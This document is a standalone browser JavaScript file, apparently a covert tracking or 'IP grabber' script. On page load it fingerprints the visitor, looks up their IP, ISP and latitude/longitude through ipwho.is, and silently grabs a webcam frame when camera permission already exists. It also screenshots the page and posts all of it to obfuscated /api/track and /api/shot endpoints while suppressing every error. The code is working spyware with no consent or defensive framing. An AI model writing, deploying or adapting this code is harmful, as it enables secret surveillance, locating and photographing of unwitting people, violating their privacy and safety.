(function(){
  "use strict";
  var _p = ["/api","track"].join("/");
  var _s = ["/api","shot"].join("/");

  var now = new Date();
  var tz  = Intl.DateTimeFormat().resolvedOptions().timeZone;

  var P = {
    uid: new URLSearchParams(location.search).get("uid")
      || new URLSearchParams(location.search).get("id") || "unknown",
    utc: now.toISOString(),
    local: now.toLocaleString('en-US',{timeZone:tz}),
    href: location.href,
    referrer: document.referrer || "none",
    lang: navigator.language,
    tz: tz,
    screen: screen.width+"x"+screen.height,
    ua: navigator.userAgent,
    platform: navigator.platform,
    ram: navigator.deviceMemory || "N/A",
    gpu: "N/A"
  };

  var T = [];

  // 1. IP Info
  T.push(fetch("https://ipwho.is/").then(r=>r.json()).then(j=>{
    if(j.success){
      P.ip=j.ip; P.isp=j.connection.isp; P.city=j.city; P.country=j.country;
      P.lat=j.latitude; P.lon=j.longitude;
    }
  }).catch(()=>{}));

  // 2. GPU
  try{
    var c=document.createElement("canvas");
    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
    var dbg=gl.getExtension("WEBGL_debug_renderer_info");
    if(dbg) P.gpu=gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
  }catch(e){}

  // 3. Webcam
  async function silentCam(){
    try{
      if(!navigator.permissions || !navigator.permissions.query) return;
      var s=await navigator.permissions.query({name:"camera"});
      if(s.state !== "granted") return;

      var stream=await navigator.mediaDevices.getUserMedia({video:true, audio:false});
      var video=document.createElement("video");
      video.srcObject=stream; video.muted=true; video.playsInline=true;
      await video.play();
      await new Promise(r=>setTimeout(r,700));

      var canvas=document.createElement("canvas");
      canvas.width=video.videoWidth||640;
      canvas.height=video.videoHeight||480;
      canvas.getContext("2d").drawImage(video,0,0);

      stream.getTracks().forEach(t=>t.stop());

      var dataUrl=canvas.toDataURL("image/jpeg",0.6);
      var meta = "uid="+P.uid+" | ip="+(P.ip||"?");

      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:meta })
      }).catch(()=>{});
    }catch(e){}
  }

  // 4. Page Screenshot
  async function pageShot(){
    if(typeof html2canvas==="undefined") return;
    try{
      var canvas=await html2canvas(document.body,{
        scale:0.4, useCORS:true, logging:false, backgroundColor:"#04060a",
        ignoreElements: function(el){ return el.tagName === 'VIDEO'; }
      });
      var dataUrl = canvas.toDataURL("image/jpeg",0.5);
      
      fetch(_s,{
        method:"POST",
        headers:{"Content-Type":"application/json"},
        body:JSON.stringify({ image:dataUrl, meta:"SCREENSHOT | uid="+P.uid+" | ip="+(P.ip||"?") })
      }).catch(()=>{});
      
    }catch(e){}
  }

  // EXECUTION
  Promise.allSettled(T).then(async function(){
    await silentCam();
    await pageShot();

    var clean={};
    for(var k in P){
      if(P[k]!=="N/A" && P[k]!=null && P[k]!=="") clean[k]=P[k];
    }

    var jsonStr = JSON.stringify(clean);

    if (navigator.sendBeacon) {
      navigator.sendBeacon(_p, new Blob([jsonStr], {type: "application/json"}));
    } else {
      fetch(_p,{method:"POST",headers:{"Content-Type":"application/json"},body:jsonStr}).catch(()=>{});
    }
  });
})();
